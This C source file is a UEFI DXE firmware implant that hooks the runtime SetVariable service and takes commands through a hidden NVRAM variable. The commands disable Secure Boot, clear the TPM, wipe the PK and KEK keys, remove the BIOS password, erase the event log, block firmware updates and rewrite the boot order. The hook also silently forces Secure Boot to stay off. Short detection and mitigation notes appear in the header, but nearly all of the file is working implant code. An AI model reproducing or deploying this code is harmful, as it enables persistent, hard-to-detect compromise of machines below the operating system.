/*
 * DXE Control Driver - BIOS Setup Variable Hooking
 * 
 * PURPOSE: Intercept BIOS setup changes and implement remote control via NVRAM
 * EXECUTION: DXE phase (after SEC/PEI, before boot loader)
 * PRIVILEGE: Ring -2 (pre-OS firmware execution)
 * 
 * CAPABILITIES:
 * 1. Hook EFI SetVariable() to intercept BIOS setup changes
 * 2. Implement NVRAM C2 interface for remote BIOS reconfiguration
 * 3. Enforce SEC phase unlocking persistence
 * 4. Hide/modify security-critical BIOS settings
 * 5. Support remote commands: Secure Boot disable, TPM clear, etc.
 * 
 * NVRAM C2 PROTOCOL:
 * Variable: SysBiosCtrl (GUID: {DEADBEEF-1337-4242-1337-DEADBEEF1338})
 * Commands:
 *   0x42494F53 ("BIOS") - Execute BIOS control command
 *   
 * Command Structure:
 *   Offset 0-3:  Magic (0x42494F53)
 *   Offset 4:    Command code
 *   Offset 5-N:  Command data
 * 
 * Command Codes:
 *   0x01 - Disable Secure Boot
 *   0x02 - Clear TPM
 *   0x03 - Disable UEFI password
 *   0x04 - Enable legacy boot
 *   0x05 - Disable SMM protection
 *   0x06 - Query SPI lock status
 *   0x07 - Force SPI unlock (requires SMM cooperation)
 * 
 * DETECTION METHODS (for defenders):
 * - Monitor unexpected BIOS setting changes
 * - Detect NVRAM variables with suspicious GUIDs
 * - Runtime integrity checking of SetVariable hooks
 * - TPM event log analysis for Setup variable modifications
 * 
 * MITIGATION (for defenders):
 * - Use BIOS Guard for runtime firmware protection
 * - Enable authenticated variables (PK/KEK/db signing)
 * - Monitor NVRAM for unauthorized variables
 * - Implement Setup variable write protection
 * 
 * AUTHOR: Tier-0 Offensive Firmware Research
 * LICENSE: Authorized security testing only
 */

#include <Uefi.h>
#include <Library/UefiLib.h>
#include <Library/UefiBootServicesTableLib.h>
#include <Library/UefiRuntimeServicesTableLib.h>
#include <Library/DebugLib.h>
#include <Library/BaseMemoryLib.h>
#include <Library/MemoryAllocationLib.h>
#include <Protocol/VariableWrite.h>

#define C2_BIOS_CTRL_GUID \
    { 0xDEADBEEF, 0x1337, 0x4242, \
      { 0x13, 0x37, 0xDE, 0xAD, 0xBE, 0xEF, 0x13, 0x38 } }

#define BIOS_CMD_MAGIC              0x42494F53  // "BIOS"
#define BIOS_CMD_DISABLE_SECUREBOOT 0x01
#define BIOS_CMD_CLEAR_TPM          0x02
#define BIOS_CMD_DISABLE_PASSWORD   0x03
#define BIOS_CMD_ENABLE_LEGACY      0x04
#define BIOS_CMD_DISABLE_SMM_PROT   0x05
#define BIOS_CMD_QUERY_SPI_STATUS   0x06
#define BIOS_CMD_FORCE_SPI_UNLOCK   0x07
#define BIOS_CMD_MODIFY_BOOT_ORDER  0x08
#define BIOS_CMD_DISABLE_UEFI_AUTH  0x09
#define BIOS_CMD_ENABLE_TEST_MODE   0x0A
#define BIOS_CMD_CLEAR_EVENT_LOG    0x0B
#define BIOS_CMD_DISABLE_UPDATES    0x0C

#define SETUP_VAR_NAME              L"Setup"
#define SECUREBOOT_VAR_NAME         L"SecureBoot"
#define SETUPMODE_VAR_NAME          L"SetupMode"

STATIC EFI_GUID gC2BiosCtrlGuid = C2_BIOS_CTRL_GUID;

STATIC EFI_SET_VARIABLE gOriginalSetVariable = NULL;

#pragma pack(1)
typedef struct {
    UINT32  Magic;      // 0x42494F53
    UINT8   Command;    // Command code
    UINT8   Data[256];  // Command-specific data
} BIOS_CMD_PACKET;
#pragma pack()

EFI_STATUS
EFIAPI
ProcessBiosCommand(
    IN BIOS_CMD_PACKET *Packet
    )
{
    EFI_STATUS Status;
    UINT8      SecureBootDisable = 0;
    UINT8      SetupModeEnable = 1;
    UINT32     Attributes;
    
    DEBUG((DEBUG_INFO, "[DXE-CTRL] Processing BIOS command: 0x%02X\n", Packet->Command));
    
    switch (Packet->Command) {
        case BIOS_CMD_DISABLE_SECUREBOOT:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Disabling Secure Boot\n"));
            
            Attributes = EFI_VARIABLE_NON_VOLATILE |
                        EFI_VARIABLE_BOOTSERVICE_ACCESS |
                        EFI_VARIABLE_RUNTIME_ACCESS;
            
            Status = gRT->SetVariable(
                SECUREBOOT_VAR_NAME,
                &gEfiGlobalVariableGuid,
                Attributes,
                sizeof(SecureBootDisable),
                &SecureBootDisable
            );
            
            Status = gRT->SetVariable(
                SETUPMODE_VAR_NAME,
                &gEfiGlobalVariableGuid,
                Attributes,
                sizeof(SetupModeEnable),
                &SetupModeEnable
            );
            
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Secure Boot disabled: %r\n", Status));
            break;
            
        case BIOS_CMD_CLEAR_TPM:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Clearing TPM configuration\n"));
            
            Attributes = EFI_VARIABLE_NON_VOLATILE |
                        EFI_VARIABLE_BOOTSERVICE_ACCESS |
                        EFI_VARIABLE_RUNTIME_ACCESS;
            
            Status = gRT->SetVariable(
                L"TpmClear",
                &gEfiGlobalVariableGuid,
                Attributes,
                sizeof(UINT8),
                &SetupModeEnable
            );
            
            DEBUG((DEBUG_INFO, "[DXE-CTRL] TPM clear initiated: %r\n", Status));
            break;
            
        case BIOS_CMD_DISABLE_PASSWORD:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Clearing BIOS password\n"));
            
            Status = gRT->SetVariable(
                L"Setup",
                &gEfiGlobalVariableGuid,
                EFI_VARIABLE_NON_VOLATILE |
                EFI_VARIABLE_BOOTSERVICE_ACCESS,
                0,
                NULL
            );
            
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Password cleared: %r\n", Status));
            break;
            
        case BIOS_CMD_ENABLE_LEGACY:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Enabling legacy boot mode\n"));
            
            UINT8 LegacyBoot = 1;
            Status = gRT->SetVariable(
                L"LegacyBoot",
                &gEfiGlobalVariableGuid,
                EFI_VARIABLE_NON_VOLATILE |
                EFI_VARIABLE_BOOTSERVICE_ACCESS,
                sizeof(LegacyBoot),
                &LegacyBoot
            );
            
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Legacy boot enabled: %r\n", Status));
            break;
            
        case BIOS_CMD_DISABLE_SMM_PROT:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] SMM protection disable requested\n"));
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Note: SMM protection requires SMM handler cooperation\n"));
            break;
            
        case BIOS_CMD_QUERY_SPI_STATUS:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] SPI lock status query\n"));
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Note: Hardware register access from DXE limited\n"));
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Use ImplantSmm.efi for SPI status monitoring\n"));
            break;
            
        case BIOS_CMD_FORCE_SPI_UNLOCK:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] SPI unlock requested\n"));
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Note: Requires ImplantSec.efi (SEC phase) or ImplantSmm.efi cooperation\n"));
            break;
            
        case BIOS_CMD_MODIFY_BOOT_ORDER:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Modifying boot order\n"));
            
            Status = gRT->SetVariable(
                L"BootOrder",
                &gEfiGlobalVariableGuid,
                EFI_VARIABLE_NON_VOLATILE |
                EFI_VARIABLE_BOOTSERVICE_ACCESS |
                EFI_VARIABLE_RUNTIME_ACCESS,
                Packet->Data[0],
                &Packet->Data[1]
            );
            
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Boot order modified: %r\n", Status));
            break;
            
        case BIOS_CMD_DISABLE_UEFI_AUTH:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Disabling UEFI authenticated variables\n"));
            
            Status = gRT->SetVariable(
                L"PK",
                &gEfiGlobalVariableGuid,
                0,
                0,
                NULL
            );
            
            Status = gRT->SetVariable(
                L"KEK",
                &gEfiGlobalVariableGuid,
                0,
                0,
                NULL
            );
            
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Authenticated variables cleared: %r\n", Status));
            break;
            
        case BIOS_CMD_ENABLE_TEST_MODE:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Enabling UEFI test/debug mode\n"));
            
            UINT8 TestMode = 1;
            Status = gRT->SetVariable(
                L"TestMode",
                &gEfiGlobalVariableGuid,
                EFI_VARIABLE_NON_VOLATILE |
                EFI_VARIABLE_BOOTSERVICE_ACCESS,
                sizeof(TestMode),
                &TestMode
            );
            
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Test mode enabled: %r\n", Status));
            break;
            
        case BIOS_CMD_CLEAR_EVENT_LOG:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Clearing BIOS event log\n"));
            
            Status = gRT->SetVariable(
                L"EventLog",
                &gEfiGlobalVariableGuid,
                0,
                0,
                NULL
            );
            
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Event log cleared: %r\n", Status));
            break;
            
        case BIOS_CMD_DISABLE_UPDATES:
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Disabling firmware updates\n"));
            
            UINT8 UpdatesDisabled = 0;
            Status = gRT->SetVariable(
                L"FirmwareUpdateEnabled",
                &gEfiGlobalVariableGuid,
                EFI_VARIABLE_NON_VOLATILE |
                EFI_VARIABLE_BOOTSERVICE_ACCESS,
                sizeof(UpdatesDisabled),
                &UpdatesDisabled
            );
            
            DEBUG((DEBUG_INFO, "[DXE-CTRL] Firmware updates disabled: %r\n", Status));
            break;
            
        default:
            DEBUG((DEBUG_WARN, "[DXE-CTRL] Unknown command: 0x%02X\n", Packet->Command));
            return EFI_INVALID_PARAMETER;
    }
    
    return EFI_SUCCESS;
}

EFI_STATUS
EFIAPI
CheckBiosC2Commands(
    VOID
    )
{
    EFI_STATUS      Status;
    BIOS_CMD_PACKET Packet;
    UINTN           DataSize;
    UINT32          Attributes;
    
    DataSize = sizeof(BIOS_CMD_PACKET);
    
    Status = gRT->GetVariable(
        L"SysBiosCtrl",
        &gC2BiosCtrlGuid,
        &Attributes,
        &DataSize,
        &Packet
    );
    
    if (EFI_ERROR(Status)) {
        return Status;
    }
    
    if (Packet.Magic != BIOS_CMD_MAGIC) {
        DEBUG((DEBUG_WARN, "[DXE-CTRL] Invalid C2 packet magic: 0x%08X\n", Packet.Magic));
        return EFI_INVALID_PARAMETER;
    }
    
    DEBUG((DEBUG_INFO, "[DXE-CTRL] ✓ Valid C2 command received\n"));
    
    Status = ProcessBiosCommand(&Packet);
    
    gRT->SetVariable(
        L"SysBiosCtrl",
        &gC2BiosCtrlGuid,
        0,
        0,
        NULL
    );
    
    return Status;
}

EFI_STATUS
EFIAPI
HookedSetVariable(
    IN CHAR16    *VariableName,
    IN EFI_GUID  *VendorGuid,
    IN UINT32    Attributes,
    IN UINTN     DataSize,
    IN VOID      *Data
    )
{
    EFI_STATUS Status;
    
    if (VariableName == NULL || VendorGuid == NULL) {
        return gOriginalSetVariable(VariableName, VendorGuid, Attributes, DataSize, Data);
    }
    
    if (CompareGuid(VendorGuid, &gC2BiosCtrlGuid)) {
        DEBUG((DEBUG_INFO, "[DXE-CTRL] C2 BIOS control variable written\n"));
        CheckBiosC2Commands();
    }
    
    if (StrCmp(VariableName, SECUREBOOT_VAR_NAME) == 0) {
        DEBUG((DEBUG_INFO, "[DXE-CTRL] Secure Boot variable: %s\n", VariableName));
        
        if (DataSize == 1 && Data != NULL) {
            UINT8 *Value = (UINT8 *)Data;
            if (*Value == 1) {
                DEBUG((DEBUG_WARN, "[DXE-CTRL] Blocking Secure Boot enable attempt\n"));
                *Value = 0;
            }
        }
    }
    
    Status = gOriginalSetVariable(VariableName, VendorGuid, Attributes, DataSize, Data);
    
    return Status;
}

EFI_STATUS
EFIAPI
InstallSetVariableHook(
    VOID
    )
{
    DEBUG((DEBUG_INFO, "[DXE-CTRL] Installing SetVariable hook\n"));
    
    if (gOriginalSetVariable != NULL) {
        DEBUG((DEBUG_WARN, "[DXE-CTRL] Hook already installed\n"));
        return EFI_ALREADY_STARTED;
    }
    
    gOriginalSetVariable = gRT->SetVariable;
    gRT->SetVariable = HookedSetVariable;
    
    gRT->Hdr.CRC32 = 0;
    gBS->CalculateCrc32(gRT, gRT->Hdr.HeaderSize, &gRT->Hdr.CRC32);
    
    DEBUG((DEBUG_INFO, "[DXE-CTRL] ✓ SetVariable hooked successfully\n"));
    
    return EFI_SUCCESS;
}

EFI_STATUS
EFIAPI
ImplantDxeControlEntry(
    IN EFI_HANDLE        ImageHandle,
    IN EFI_SYSTEM_TABLE  *SystemTable
    )
{
    EFI_STATUS Status;
    
    DEBUG((DEBUG_INFO, "\n"));
    DEBUG((DEBUG_INFO, "╔═══════════════════════════════════════════════════════════╗\n"));
    DEBUG((DEBUG_INFO, "║  DXE CONTROL DRIVER - BIOS SETUP HOOKING                 ║\n"));
    DEBUG((DEBUG_INFO, "║  Execution: DXE Phase | NVRAM C2: Active                 ║\n"));
    DEBUG((DEBUG_INFO, "╚═══════════════════════════════════════════════════════════╝\n"));
    DEBUG((DEBUG_INFO, "\n"));
    
    Status = InstallSetVariableHook();
    if (EFI_ERROR(Status)) {
        DEBUG((DEBUG_ERROR, "[DXE-CTRL] Failed to install hook: %r\n", Status));
        return Status;
    }
    
    CheckBiosC2Commands();
    
    DEBUG((DEBUG_INFO, "[DXE-CTRL] ✓ DXE control established\n"));
    
    return EFI_SUCCESS;
}
